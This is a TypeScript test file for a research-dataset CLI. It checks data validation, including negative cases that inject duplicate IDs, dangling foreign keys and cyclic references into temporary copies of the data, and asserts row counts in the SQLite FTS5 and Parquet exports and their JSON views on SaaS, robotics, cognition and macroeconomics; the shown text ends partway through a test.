import { Database } from 'bun:sqlite'
import { describe, expect, test } from 'bun:test'
import { createHash } from 'node:crypto'
import {
  appendFileSync,
  cpSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  rmSync,
  statSync,
  writeFileSync
} from 'node:fs'
import { tmpdir } from 'node:os'
import { join, resolve } from 'node:path'
import {
  computePhase3SourceIds,
  computePhase4SourceIds,
  computePhase5SourceIds,
  computePhase6SourceIds,
  computePhase7SourceIds,
  computePhase8SourceIds,
  computePhase9SourceIds,
  computePhase10SourceIds,
  computePhase11SourceIds,
  mergeStagedRun,
  PrismaTracker,
  RING2B_SPOF_NODE_IDS,
  stageRun
} from '@ai-research/pipeline'
import { buildCroissantMetadata, isPermissiveSnapshotLicense } from '@ai-research/schema'
import { parquetReadObjects } from 'hyparquet'
import { buildDatabase } from '../src/db-builder.ts'
import { exportParquet } from '../src/parquet-exporter.ts'
import { validateDataset } from '../src/validator.ts'

const REPO_ROOT = resolve(import.meta.dir, '../../..')

const copyRepoToTmp = (tmp: string): void => {
  cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
  if (existsSync(join(REPO_ROOT, 'content'))) {
    cpSync(join(REPO_ROOT, 'content'), join(tmp, 'content'), { recursive: true })
  }
}

describe('@ai-research/cli validation, SQLite FTS5, and Parquet round-trip', () => {
  test('canonical repository data/ passes full 4-pass validation with zero errors', () => {
    const report = validateDataset(REPO_ROOT)
    if (!report.ok) {
      console.error(report.errors)
    }
    expect(report.ok).toBe(true)
    expect(report.errors.length).toBe(0)
    expect(report.totalRows).toBeGreaterThanOrEqual(250)
    expect(report.counts.eras).toBe(5)
    expect(report.counts.fields).toBe(28)
    expect(report.counts.blockers).toBe(13)
    expect(report.counts.regimes).toBe(5)
    expect(report.counts.historical_bubbles).toBe(8)
    expect(report.counts.long_waves).toBe(7)
    expect(report.counts.supply_chokepoints).toBe(19)
    expect(report.counts.robot_platforms).toBeGreaterThanOrEqual(9)
    expect(report.counts.key_figures).toBeGreaterThanOrEqual(25)
    expect(report.counts.cross_ring_mechanisms).toBeGreaterThanOrEqual(6)
    expect(report.counts.synthesis_findings).toBeGreaterThanOrEqual(4)
  })

  test('validator hard-fails on duplicate IDs, dangling FKs, and cyclic parent_model_id', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-neg-'))
    try {
      copyRepoToTmp(tmp)

      // 1. Inject duplicate org ID
      const orgsPath = join(tmp, 'data/registries/orgs.yaml')
      const origOrgs = readFileSync(orgsPath, 'utf-8')
      writeFileSync(
        orgsPath,
        `${origOrgs}\n- id: openai\n  name: "Duplicate OpenAI"\n  org_type: frontier_lab\n  country_iso2: US\n`
      )
      const dupReport = validateDataset(tmp)
      expect(dupReport.ok).toBe(false)
      expect(dupReport.errors.some((e) => e.pass === 'uniqueness' && e.table === 'orgs')).toBe(true)

      // Restore orgs, inject dangling FK in families.yaml
      writeFileSync(orgsPath, origOrgs)
      const famPath = join(tmp, 'data/registries/families.yaml')
      const origFam = readFileSync(famPath, 'utf-8')
      writeFileSync(
        famPath,
        `${origFam}\n- id: ghost-family\n  org_id: non-existent-org\n  name: "Ghost"\n  architecture_lineage: decoder_dense\n  first_release_date: "2026-01-01"\n`
      )
      const fkReport = validateDataset(tmp)
      expect(fkReport.ok).toBe(false)
      expect(fkReport.errors.some((e) => e.pass === 'foreign_key' && e.table === 'families')).toBe(true)

      // Restore families, inject cyclic parent_model_id in models.yaml
      writeFileSync(famPath, origFam)
      const modelsPath = join(tmp, 'data/registries/models.yaml')
      const origModels = readFileSync(modelsPath, 'utf-8')
      writeFileSync(
        modelsPath,
        `${origModels}
- id: openai/cycle-a
  family_id: gpt
  org_id: openai
  era_id: epoch-4-rlvr-agents-computer-use
  tier: 1
  name: "Cycle A"
  release_date: "2026-01-01"
  parent_model_id: openai/cycle-b
  modality_class: llm_text
  input_modalities: [text]
  output_modalities: [text]
  openness_level: L0_closed_api
  license_spdx: "Proprietary"
- id: openai/cycle-b
  family_id: gpt
  org_id: openai
  era_id: epoch-4-rlvr-agents-computer-use
  tier: 1
  name: "Cycle B"
  release_date: "2026-01-02"
  parent_model_id: openai/cycle-a
  modality_class: llm_text
  input_modalities: [text]
  output_modalities: [text]
  openness_level: L0_closed_api
  license_spdx: "Proprietary"
`
      )
      const cycleReport = validateDataset(tmp)
      expect(cycleReport.ok).toBe(false)
      expect(cycleReport.errors.some((e) => e.pass === 'policy' && e.message.includes('Cyclic'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('buildDatabase and exportParquet produce verified SQLite FTS5, Croissant FAIR metadata, and readable Parquet files', async () => {
    const tmpDist = mkdtempSync(join(tmpdir(), 'ai-research-dist-'))
    try {
      const dbResult = buildDatabase(REPO_ROOT, tmpDist)
      expect(existsSync(dbResult.dbPath)).toBe(true)
      expect(existsSync(dbResult.croissantPath)).toBe(true)
      expect(dbResult.ftsIndexedRows).toBeGreaterThanOrEqual(200)
      expect(dbResult.viewsWritten.length).toBe(88)
      expect(existsSync(join(tmpDist, 'views', 'v_software_saas_forecast_scorecard.json'))).toBe(true)
      expect(existsSync(join(tmpDist, 'views', 'v_methodology_quality_audits.json'))).toBe(true)
      const swFcRows = JSON.parse(
        readFileSync(join(tmpDist, 'views', 'v_software_saas_forecast_scorecard.json'), 'utf-8')
      ) as { forecast_id: string }[]
      expect(swFcRows.length).toBeGreaterThanOrEqual(31)
      expect(existsSync(join(tmpDist, 'views', 'v_saas_equilibrium_panel.json'))).toBe(true)
      const eqRows = JSON.parse(readFileSync(join(tmpDist, 'views', 'v_saas_equilibrium_panel.json'), 'utf-8')) as {
        org_id: string | null
        pricing_cohort_binary: string
        benchmark_snapshot_id: string | null
      }[]
      expect(eqRows.length).toBe(283)
      expect(new Set(eqRows.map((r) => r.org_id)).size).toBe(40)
      expect(eqRows.some((r) => r.org_id === 'zoominfo' && r.benchmark_snapshot_id !== null)).toBe(true)
      expect(
        eqRows.every(
          (r) => r.pricing_cohort_binary === 'per_seat' || r.pricing_cohort_binary === 'non_seat_hybrid_usage_outcome'
        )
      ).toBe(true)
      expect(existsSync(join(tmpDist, 'views', 'v_post_ai_archetypes.json'))).toBe(true)
      const archRows = JSON.parse(readFileSync(join(tmpDist, 'views', 'v_post_ai_archetypes.json'), 'utf-8')) as {
        id: string
        archetype_class: string
        is_negative_control: number
        code_commoditization_exposure_1_5: number
        code_insulation_1_5: number
        analog_count: number
        non_survivor_analog_count: number
      }[]
      expect(archRows.length).toBe(9)
      expect(archRows.filter((r) => r.is_negative_control === 1).length).toBe(1)
      expect(
        archRows.every(
          (r) =>
            r.code_insulation_1_5 === 6 - r.code_commoditization_exposure_1_5 &&
            r.analog_count >= 6 &&
            r.non_survivor_analog_count >= 1
        )
      ).toBe(true)
      expect(existsSync(join(tmpDist, 'views', 'v_ai_micro_saas_saturation_panel.json'))).toBe(true)
      const satPanelRows = JSON.parse(
        readFileSync(join(tmpDist, 'views', 'v_ai_micro_saas_saturation_panel.json'), 'utf-8')
      ) as { panel_dimension: string; source_id: string | null }[]
      expect(new Set(satPanelRows.map((r) => r.panel_dimension)).size).toBe(4)
      expect(satPanelRows.every((r) => r.source_id !== null && r.source_id.length > 0)).toBe(true)
      expect(existsSync(join(tmpDist, 'views', 'v_saas_market_panel.json'))).toBe(true)
      expect(existsSync(join(tmpDist, 'views', 'v_saas_benchmarks_and_pivots.json'))).toBe(true)
      const saasBenchRows = JSON.parse(
        readFileSync(join(tmpDist, 'views', 'v_saas_benchmarks_and_pivots.json'), 'utf-8')
      ) as {
        snapshot_id: string
        org_id: string | null
        ticker_or_cohort: string
        net_dollar_retention_pct: number | null
        ndr_disclosure_status: string | null
        cac_payback_months: number | null
        cac_payback_method: string | null
        ev_ntm_revenue_multiple: number | null
        ev_multiple_basis: string | null
      }[]
      expect(saasBenchRows.some((r) => r.ticker_or_cohort === 'BVP-EMCLOUD')).toBe(true)
      expect(saasBenchRows.some((r) => r.ticker_or_cohort === 'KEYBANC-SAPPHIRE-PRIVATE-SAAS')).toBe(true)
      expect(saasBenchRows.some((r) => r.ticker_or_cohort === 'BENCHMARKIT-PRIVATE-SAAS')).toBe(true)
      expect(saasBenchRows.some((r) => r.org_id === 'intercom')).toBe(true)
      expect(saasBenchRows.some((r) => r.org_id === 'zendesk')).toBe(true)
      expect(
        saasBenchRows.every(
          (r) =>
            (r.ev_ntm_revenue_multiple === null || r.ev_multiple_basis !== null) &&
            (r.cac_payback_months === null || r.cac_payback_method !== null) &&
            (r.net_dollar_retention_pct === null || r.ndr_disclosure_status !== null)
        )
      ).toBe(true)
      const saasPanelRows = JSON.parse(readFileSync(join(tmpDist, 'views', 'v_saas_market_panel.json'), 'utf-8')) as {
        snapshot_id: string
        org_id: string | null
        org_sec_cik: string | null
        net_dollar_retention_pct: number | null
        cac_payback_months: number | null
        ev_ntm_revenue_multiple: number | null
      }[]
      expect(saasPanelRows.length).toBeGreaterThanOrEqual(370)
      const saasSecRows = saasPanelRows.filter((r) => r.snapshot_id.startsWith('saas-sec-'))
      expect(new Set(saasSecRows.map((r) => r.org_id)).size).toBe(40)
      expect(saasSecRows.every((r) => r.org_sec_cik !== null)).toBe(true)
      expect(
        saasSecRows.every(
          (r) =>
            r.net_dollar_retention_pct === null && r.cac_payback_months === null && r.ev_ntm_revenue_multiple === null
        )
      ).toBe(true)
      expect(existsSync(join(tmpDist, 'views', 'v_software_product_cohort.json'))).toBe(true)
      expect(existsSync(join(tmpDist, 'views', 'v_digital_ownership_revocation_events.json'))).toBe(true)
      expect(existsSync(join(tmpDist, 'views', 'v_software_survival_panel.json'))).toBe(true)
      const survivalPanelRows = JSON.parse(
        readFileSync(join(tmpDist, 'views', 'v_software_survival_panel.json'), 'utf-8')
      ) as { launch_epoch: string; initial_ownership_regime: string }[]
      expect(survivalPanelRows.length).toBe(296)
      expect(survivalPanelRows.every((r) => r.launch_epoch !== 'other' && r.initial_ownership_regime !== 'other')).toBe(
        true
      )
      const revocationRows = JSON.parse(
        readFileSync(join(tmpDist, 'views', 'v_digital_ownership_revocation_events.json'), 'utf-8')
      ) as unknown[]
      expect(revocationRows.length).toBe(31)
      const cohortRows = JSON.parse(
        readFileSync(join(tmpDist, 'views', 'v_software_product_cohort.json'), 'utf-8')
      ) as {
        segment: string
        vendor_org_id: string | null
        lifecycle_status: string
        ownership_revocability_tier: string
        era_class: string
        is_terminal_death: number
        is_distressed_or_dead: number
        perpetual_to_subscription_flag: number
        seat_to_usage_or_outcome_flag: number
        is_ai_native_2022_plus_flag: number
        is_cloud_revocable_flag: number
        is_offline_perpetual_flag: number
        is_sovereign_or_oss_flag: number
      }[]
      expect(cohortRows.length).toBe(296)
      const desktopRows = cohortRows.filter((r) => r.segment === 'desktop_creative_os_devtools')
      const saasRows = cohortRows.filter((r) => r.segment === 'b2b_web_saas')
      const gamesRows = cohortRows.filter((r) => r.segment === 'games_drm_storefronts')
      const ossRows = cohortRows.filter((r) => r.segment === 'oss_local_first')
      expect(desktopRows.length).toBe(96)
      expect(new Set(desktopRows.map((r) => r.lifecycle_status)).size).toBe(5)
      expect(new Set(desktopRows.map((r) => r.ownership_revocability_tier)).size).toBe(3)
      expect(new Set(desktopRows.map((r) => r.era_class)).size).toBe(3)
      expect(desktopRows.every((r) => r.vendor_org_id !== null)).toBe(true)
      expect(desktopRows.filter((r) => r.is_terminal_death === 1).length / desktopRows.length).toBeGreaterThanOrEqual(
        0.3
      )
      expect(
        desktopRows.filter((r) => r.is_distressed_or_dead === 1).length / desktopRows.length
      ).toBeGreaterThanOrEqual(0.45)
      expect(desktopRows.filter((r) => r.perpetual_to_subscription_flag === 1).length).toBeGreaterThanOrEqual(10)

      expect(saasRows.length).toBe(120)
      expect(new Set(saasRows.map((r) => r.lifecycle_status)).size).toBe(5)
      expect(new Set(saasRows.map((r) => r.era_class)).size).toBe(3)
      expect(saasRows.every((r) => r.vendor_org_id !== null)).toBe(true)
      expect(saasRows.filter((r) => r.is_cloud_revocable_flag === 1).length / saasRows.length).toBeGreaterThanOrEqual(
        0.85
      )

      expect(gamesRows.length).toBe(40)
      expect(new Set(gamesRows.map((r) => r.lifecycle_status)).size).toBe(5)
      expect(new Set(gamesRows.map((r) => r.ownership_revocability_tier)).size).toBe(3)
      expect(new Set(gamesRows.map((r) => r.era_class)).size).toBe(3)
      expect(gamesRows.every((r) => r.vendor_org_id !== null)).toBe(true)
      expect(gamesRows.filter((r) => r.is_offline_perpetual_flag === 1).length).toBe(7)
      expect(gamesRows.filter((r) => r.is_terminal_death === 1).length / gamesRows.length).toBeGreaterThanOrEqual(0.35)

      expect(ossRows.length).toBe(40)
      expect(new Set(ossRows.map((r) => r.lifecycle_status)).size).toBe(5)
      expect(new Set(ossRows.map((r) => r.era_class)).size).toBe(3)
      expect(ossRows.every((r) => r.vendor_org_id !== null)).toBe(true)
      expect(ossRows.filter((r) => r.is_cloud_revocable_flag === 1).length).toBe(0)
      expect(ossRows.filter((r) => r.is_offline_perpetual_flag === 1).length / ossRows.length).toBeGreaterThanOrEqual(
        0.85
      )
      expect(ossRows.filter((r) => r.is_sovereign_or_oss_flag === 1).length).toBe(40)
      expect(ossRows.filter((r) => r.is_terminal_death === 1).length / ossRows.length).toBeGreaterThanOrEqual(0.2)
      expect(ossRows.filter((r) => r.lifecycle_status !== 'active').length / ossRows.length).toBeGreaterThanOrEqual(
        0.35
      )
      expect(saasRows.filter((r) => r.ownership_revocability_tier === 'offline_perpetual').length).toBe(0)
      expect(saasRows.filter((r) => r.is_terminal_death === 1).length / saasRows.length).toBeGreaterThanOrEqual(0.3)
      expect(saasRows.filter((r) => r.is_distressed_or_dead === 1).length / saasRows.length).toBeGreaterThanOrEqual(
        0.45
      )
      expect(saasRows.filter((r) => r.seat_to_usage_or_outcome_flag === 1).length).toBeGreaterThanOrEqual(6)
      expect(saasRows.filter((r) => r.is_ai_native_2022_plus_flag === 1).length).toBeGreaterThanOrEqual(25)
      expect(existsSync(join(tmpDist, 'views', 'v_software_supply_series.json'))).toBe(true)
      const swSupplyRows = JSON.parse(
        readFileSync(join(tmpDist, 'views', 'v_software_supply_series.json'), 'utf-8')
      ) as {
        registry_source: string
        segment: string
        era_class: string
        series_kind: string
        supply_layer: string
        yoy_pct_change: number | null
      }[]
      expect(swSupplyRows.length).toBeGreaterThanOrEqual(1000)
      expect(new Set(swSupplyRows.map((r) => r.registry_source)).size).toBe(15)
      expect(new Set(swSupplyRows.map((r) => r.segment)).size).toBe(4)
      expect(new Set(swSupplyRows.map((r) => r.era_class)).size).toBe(3)
      expect(new Set(swSupplyRows.map((r) => r.series_kind)).size).toBe(3)
      expect(new Set(swSupplyRows.map((r) => r.supply_layer)).size).toBe(4)
      expect(
        swSupplyRows
          .filter((r) => r.series_kind === 'cumulative_or_distribution_snapshot')
          .every((r) => r.yoy_pct_change === null)
      ).toBe(true)
      expect(existsSync(join(tmpDist, 'views', 'v_power_equilibria_forecast_scorecard.json'))).toBe(true)
      const pwFcstRows = JSON.parse(
        readFileSync(join(tmpDist, 'views', 'v_power_equilibria_forecast_scorecard.json'), 'utf-8')
      ) as { forecast_id: string }[]
      expect(pwFcstRows.length).toBeGreaterThanOrEqual(26)
      expect(existsSync(join(tmpDist, 'views', 'v_methodology_sessions.json'))).toBe(true)
      expect(existsSync(join(tmpDist, 'views', 'v_methodology_phase_metrics.json'))).toBe(true)
      expect(existsSync(join(tmpDist, 'views', 'v_power_equilibria_panel.json'))).toBe(true)
      const pwPanel = JSON.parse(readFileSync(join(tmpDist, 'views', 'v_power_equilibria_panel.json'), 'utf-8')) as {
        case_id: string
        equilibrium_polarity: string
        lm_lock_in_degree: string
        gamma_timescale_bucket: string
      }[]
      expect(pwPanel.length).toBe(21)
      expect(pwPanel.some((r) => r.lm_lock_in_degree === 'other')).toBe(false)
      expect(pwPanel.some((r) => r.gamma_timescale_bucket === 'other')).toBe(false)
      expect(pwPanel.filter((r) => r.equilibrium_polarity === 'power_ess_lock_in').length).toBe(7)
      expect(pwPanel.filter((r) => r.equilibrium_polarity === 'cooperative_or_commons_equilibrium').length).toBe(7)
      expect(pwPanel.filter((r) => r.equilibrium_polarity === 'contested_mixed_regime').length).toBe(7)
      expect(existsSync(join(tmpDist, 'views', 'v_niche_construction_equilibria.json'))).toBe(true)
      const ncCases = JSON.parse(
        readFileSync(join(tmpDist, 'views', 'v_niche_construction_equilibria.json'), 'utf-8')
      ) as {
        case_id: string
        domain_scale: string
        equilibrium_polarity: string
      }[]
      expect(ncCases.length).toBe(21)
      expect(new Set(ncCases.map((r) => r.domain_scale)).size).toBe(6)
      expect(ncCases.filter((r) => r.equilibrium_polarity === 'power_ess_lock_in').length).toBe(7)
      expect(ncCases.filter((r) => r.equilibrium_polarity === 'cooperative_or_commons_equilibrium').length).toBe(7)
      expect(ncCases.filter((r) => r.equilibrium_polarity === 'contested_mixed_regime').length).toBe(7)
      expect(existsSync(join(tmpDist, 'views', 'v_neuromodulatory_loops.json'))).toBe(true)
      const nmLoops = JSON.parse(readFileSync(join(tmpDist, 'views', 'v_neuromodulatory_loops.json'), 'utf-8')) as {
        id: string
        primary_neuromodulator_class: string
        evolutionary_conservation_level: string
      }[]
      expect(nmLoops.length).toBe(10)
      expect(new Set(nmLoops.map((r) => r.primary_neuromodulator_class)).size).toBe(7)
      expect(new Set(nmLoops.map((r) => r.evolutionary_conservation_level)).size).toBe(4)
      expect(existsSync(join(tmpDist, 'views', 'v_cognition_forecast_scorecard.json'))).toBe(true)
      const cogFc = JSON.parse(
        readFileSync(join(tmpDist, 'views', 'v_cognition_forecast_scorecard.json'), 'utf-8')
      ) as {
        forecast_id: string
      }[]
      expect(cogFc.length).toBeGreaterThanOrEqual(26)
      expect(existsSync(join(tmpDist, 'views', 'v_brain_subsystems.json'))).toBe(true)
      expect(existsSync(join(tmpDist, 'views', 'v_human_ai_bandwidth.json'))).toBe(true)
      expect(existsSync(join(tmpDist, 'views', 'v_cognition_inverse_moravec_panel.json'))).toBe(true)
      const invPanel = JSON.parse(
        readFileSync(join(tmpDist, 'views', 'v_cognition_inverse_moravec_panel.json'), 'utf-8')
      ) as {
        id: string
        evolutionary_class: string
        physical_actuation_flag: number
      }[]
      expect(invPanel.length).toBe(12)
      expect(new Set(invPanel.map((r) => r.id)).size).toBe(12)
      expect(invPanel.filter((r) => r.evolutionary_class === 'embodied_closed_loop').length).toBe(6)
      expect(invPanel.filter((r) => r.evolutionary_class === 'sensory_feedforward').length).toBe(2)
      expect(invPanel.filter((r) => r.evolutionary_class === 'symbolic_cultural').length).toBe(4)
      expect(invPanel.reduce((acc, r) => acc + r.physical_actuation_flag, 0)).toBe(6)
      const bwRows = JSON.parse(readFileSync(join(tmpDist, 'views', 'v_human_ai_bandwidth.json'), 'utf-8')) as {
        obs_id: string
        channel_category: string
        human_metric_unit: string
        ai_metric_value: number | null
        ratio_direction: string
        min_blended_3to1_usd: number | null
        human_reading_hour_output_usd: number | null
      }[]
      expect(bwRows.length).toBe(59)
      expect(new Set(bwRows.map((r) => r.channel_category)).size).toBe(11)
      expect(new Set(bwRows.map((r) => r.human_metric_unit)).size).toBe(6)
      const pairedBw = bwRows.filter((r) => r.ai_metric_value !== null)
      const rctBw = bwRows.filter((r) => r.channel_category === 'cognitive_prosthetic_rct')
      const humanOnlyBw = bwRows.filter(
        (r) => r.ai_metric_value === null && r.channel_category !== 'cognitive_prosthetic_rct'
      )
      expect(pairedBw.length).toBe(16)
      expect(rctBw.length).toBe(18)
      expect(humanOnlyBw.length).toBe(25)
      for (const r of pairedBw) {
        expect(r.min_blended_3to1_usd).not.toBeNull()
        expect(r.human_reading_hour_output_usd).not.toBeNull()
        expect(r.ratio_direction).toBe(
          r.human_metric_unit === 'ms'
            ? 'lower_is_better_human_over_ai'
            : r.human_metric_unit === 'watts'
              ? 'lower_is_better_ai_over_human_cost_penalty'
              : 'higher_is_better_ai_over_human'
        )
      }
      const powerBw = pairedBw.find((r) => r.obs_id === 'bw-conscious-power-watts')
      expect(powerBw).toBeDefined()
      expect(powerBw?.ratio_direction).toBe('lower_is_better_ai_over_human_cost_penalty')
      expect(powerBw?.ratio_direction).not.toBe('higher_is_better_ai_over_human')
      for (const r of rctBw) {
        expect(r.ratio_direction).toBe('signed_rct_effect_pct')
      }
      for (const r of humanOnlyBw) {
        expect(r.ratio_direction).toBe('human_only_baseline')
      }
      const brainRows = JSON.parse(readFileSync(join(tmpDist, 'views', 'v_brain_subsystems.json'), 'utf-8')) as {
        id: string
        modality_domain: string
        evolutionary_origin_bucket: string
        evolutionary_bucket_order: number
        log10_onset_years_mid: number
        onset_uncertainty_ratio: number
        moravec_polarity_score: number
        effective_bandwidth_bits_per_sec_est: number | null
        metabolic_power_share_pct_est: number | null
        source_count: number
      }[]
      expect(brainRows.length).toBe(12)
      expect(new Set(brainRows.map((r) => r.modality_domain)).size).toBe(11)
      expect(new Set(brainRows.map((r) => r.evolutionary_origin_bucket)).size).toBe(5)
      expect(brainRows[0]?.evolutionary_bucket_order).toBe(1)
      expect(brainRows[0]?.log10_onset_years_mid ?? 0).toBeGreaterThan(8.6)
      expect(brainRows[brainRows.length - 1]?.evolutionary_bucket_order).toBe(5)
      expect(brainRows[brainRows.length - 1]?.log10_onset_years_mid ?? 99).toBeLessThan(3.8)
      expect(brainRows.filter((r) => r.effective_bandwidth_bits_per_sec_est === null).length).toBe(6)
      expect(brainRows.filter((r) => r.metabolic_power_share_pct_est === null).length).toBe(6)
      expect(existsSync(join(tmpDist, 'views', 'v_long_duree_ring3_synthesis.json'))).toBe(true)
      const ring3Rows = JSON.parse(
        readFileSync(join(tmpDist, 'views', 'v_long_duree_ring3_synthesis.json'), 'utf-8')
      ) as { country_iso2: string; debt_pct_gdp_2026: number | null; mil_spend_2025_usd_b: number | null }[]
      expect(ring3Rows.length).toBe(26)
      expect(new Set(ring3Rows.map((r) => r.country_iso2)).size).toBe(26)
      for (const reqIso of ['US', 'CN', 'JP', 'DE', 'KR', 'EU', 'GLOBAL']) {
        expect(ring3Rows.some((r) => r.country_iso2 === reqIso)).toBe(true)
      }
      expect(existsSync(join(tmpDist, 'views', 'v_metascience_tfp_and_minerals.json'))).toBe(true)
      const metaRows = JSON.parse(
        readFileSync(join(tmpDist, 'views', 'v_metascience_tfp_and_minerals.json'), 'utf-8')
      ) as {
        country_iso2: string
        year: number
        novel_fda_nme_approvals: number | null
        academic_share_of_frontier_ai_pct: number | null
      }[]
      expect(metaRows.length).toBeGreaterThanOrEqual(1600)
      expect(new Set(metaRows.map((r) => `${r.country_iso2}:${r.year}`)).size).toBe(metaRows.length)
      expect(new Set(metaRows.map((r) => r.country_iso2)).size).toBe(29)
      expect(metaRows.find((r) => r.country_iso2 === 'US' && r.year === 2025)?.novel_fda_nme_approvals).toBe(46)
      expect(
        metaRows.find((r) => r.country_iso2 === 'US' && r.year === 2026)?.novel_fda_nme_approvals ?? 0
      ).toBeGreaterThanOrEqual(50)
      expect(
        metaRows.find((r) => r.country_iso2 === 'GLOBAL' && r.year === 2017)?.academic_share_of_frontier_ai_pct
      ).toBeCloseTo(34.55, 2)
      expect(
        metaRows.find((r) => r.country_iso2 === 'GLOBAL' && r.year === 2026)?.academic_share_of_frontier_ai_pct
      ).toBe(0)
      expect(existsSync(join(tmpDist, 'views', 'v_china_parallel_stack_audit.json'))).toBe(true)
      const cnStackRows = JSON.parse(
        readFileSync(join(tmpDist, 'views', 'v_china_parallel_stack_audit.json'), 'utf-8')
      ) as { id: string; china_parallel_status: string | null }[]
      expect(cnStackRows.length).toBe(19)
      expect(cnStackRows.every((r) => r.china_parallel_status !== null)).toBe(true)
      expect(existsSync(join(tmpDist, 'views', 'v_sovereign_defense_floor.json'))).toBe(true)
      const defRows = JSON.parse(readFileSync(join(tmpDist, 'views', 'v_sovereign_defense_floor.json'), 'utf-8')) as {
        country_iso2: string
        year: number
        military_spend_usd_b: number | null
        military_spend_pct_gdp: number | null
      }[]
      expect(defRows.length).toBeGreaterThanOrEqual(1500)
      expect(new Set(defRows.map((r) => r.country_iso2)).size).toBe(26)
      const usDef2025 = defRows.find((r) => r.country_iso2 === 'US' && r.year === 2025)
      const glDef2025 = defRows.find((r) => r.country_iso2 === 'GLOBAL' && r.year === 2025)
      const euDef2025 = defRows.find((r) => r.country_iso2 === 'EU' && r.year === 2025)
      expect(usDef2025?.military_spend_usd_b).toBeGreaterThan(800)
      expect(usDef2025?.military_spend_usd_b).toBeLessThan(1200)
      expect(glDef2025?.military_spend_usd_b).toBeGreaterThan(2500)
      expect(euDef2025?.military_spend_usd_b).toBeGreaterThan(350)
      expect(existsSync(join(tmpDist, 'views', 'v_demographics_fiscal_stress.json'))).toBe(true)
      const demoRows = JSON.parse(
        readFileSync(join(tmpDist, 'views', 'v_demographics_fiscal_stress.json'), 'utf-8')
      ) as {
        country_iso2: string
        year: number
        wa_pop_index_2025_100: number | null
        old_age_dependency_ratio: number | null
        labor_payroll_tax_share_of_total_rev_pct: number | null
      }[]
      expect(demoRows.length).toBeGreaterThanOrEqual(5200)
      expect(new Set(demoRows.map((r) => r.country_iso2)).size).toBe(44)
      const kr2040 = demoRows.find((r) => r.country_iso2 === 'KR' && r.year === 2040)
      const us2040 = demoRows.find((r) => r.country_iso2 === 'US' && r.year === 2040)
      const deLatestTax = demoRows
        .filter((r) => r.country_iso2 === 'DE' && r.year <= 2025 && r.labor_payroll_tax_share_of_total_rev_pct !== null)
        .sort((a, b) => b.year - a.year)[0]
      expect(kr2040?.wa_pop_index_2025_100).toBeLessThan(85)
      expect(us2040?.wa_pop_index_2025_100).toBeGreaterThan(100)
      expect(deLatestTax?.labor_payroll_tax_share_of_total_rev_pct).toBeGreaterThan(55)
      expect(deLatestTax?.labor_payroll_tax_share_of_total_rev_pct).toBeLessThan(75)
      expect(existsSync(join(tmpDist, 'views', 'v_sovereign_macro_headroom.json'))).toBe(true)
      const sovRows = JSON.parse(readFileSync(join(tmpDist, 'views', 'v_sovereign_macro_headroom.json'), 'utf-8')) as {
        country_iso2: string
        year: number
        public_debt_pct_gdp: number | null
        fiscal_headroom_gap_pct: number | null
      }[]
      expect(sovRows.length).toBeGreaterThanOrEqual(2900)
      expect(new Set(sovRows.map((r) => r.country_iso2)).size).toBe(30)
      const us1999 = sovRows.find((r) => r.country_iso2 === 'US' && r.year === 1999)
      const us2026 = sovRows.find((r) => r.country_iso2 === 'US' && r.year === 2026)
      expect(us1999?.public_debt_pct_gdp).toBeGreaterThan(50)
      expect(us1999?.public_debt_pct_gdp).toBeLessThan(70)
      expect(us2026?.public_debt_pct_gdp).toBeGreaterThan(120)
      expect(us2026?.public_debt_pct_gdp).toBeLessThan(140)
      expect(us1999?.fiscal_headroom_gap_pct).toBeGreaterThan(0)
      expect(us2026?.fiscal_headroom_gap_pct).toBeLessThan(0)
      expect(existsSync(join(tmpDist, 'views', 'v_figure_relationships.json'))).toBe(true)
      expect(existsSync(join(tmpDist, 'views', 'v_figure_stance_shifts.json'))).toBe(true)
      expect(existsSync(join(tmpDist, 'views', 'v_figure_agency_structure_panel.json'))).toBe(true)
      const agencyPanelRows = JSON.parse(
        readFileSync(join(tmpDist, 'views', 'v_figure_agency_structure_panel.json'), 'utf-8')
      ) as { figure_id: string }[]
      expect(agencyPanelRows.length).toBe(59)
      expect(existsSync(join(tmpDist, 'views', 'v_robotics_forecast_scorecard.json'))).toBe(true)
      const robFcstRows = JSON.parse(
        readFileSync(join(tmpDist, 'views', 'v_robotics_forecast_scorecard.json'), 'utf-8')
      ) as { forecast_id: string; question_cluster_id: string | null; forecaster_type: string }[]
      expect(robFcstRows.length).toBeGreaterThanOrEqual(29)
      expect(robFcstRows.some((r) => r.forecast_id === 'fcst-lab-tesla-optimus-20k-week-2028')).toBe(true)
      expect(
        robFcstRows.some(
          (r) =>
            r.question_cluster_id === 'cluster-embodied-optimus-2028' &&
            r.forecaster_type === 'ai_research_preregistered'
        )
      ).toBe(true)
      expect(existsSync(join(tmpDist, 'views', 'v_dual_front_exposure_summary.json'))).toBe(true)
      const dualFrontRows = JSON.parse(
        readFileSync(join(tmpDist, 'views', 'v_dual_front_exposure_summary.json'), 'utf-8')
      ) as { sector_group: string; dual_exposed_soc_count: number }[]
      expect(dualFrontRows.length).toBe(9)
      expect(dualFrontRows.reduce((acc, r) => acc + r.dual_exposed_soc_count, 0)).toBe(3)
      expect(existsSync(join(tmpDist, 'views', 'v_robotics_tco_replacement_curves.json'))).toBe(true)
      const tcoCurveRows = JSON.parse(
        readFileSync(join(tmpDist, 'views', 'v_robotics_tco_replacement_curves.json'), 'utf-8')
      ) as { sector_group: string; soc_count: number }[]
      expect(tcoCurveRows.length).toBe(9)
      expect(existsSync(join(tmpDist, 'views', 'v_robotics_causal_econometrics.json'))).toBe(true)
      const robEconRows = JSON.parse(
        readFileSync(join(tmpDist, 'views', 'v_robotics_causal_econometrics.json'), 'utf-8')
      ) as {
        study_id: string
        institutional_regime: string | null
        control_baseline: string | null
        measured_effect_pct: number | null
      }[]
      expect(robEconRows.length).toBe(24)
      expect(new Set(robEconRows.map((r) => r.institutional_regime)).size).toBe(6)
      expect(
        robEconRows.every((r) => !(r.control_baseline === 'observational_no_control' && r.measured_effect_pct !== null))
      ).toBe(true)
      expect(existsSync(join(tmpDist, 'views', 'v_occupation_exposure_panel.json'))).toBe(true)
      const occPanelRows = JSON.parse(
        readFileSync(join(tmpDist, 'views', 'v_occupation_exposure_panel.json'), 'utf-8')
      ) as { occ_id: string; sector_group: string; employment_thousands: number }[]
      expect(occPanelRows.length).toBe(64)
      expect(new Set(occPanelRows.map((r) => r.sector_group)).size).toBe(9)
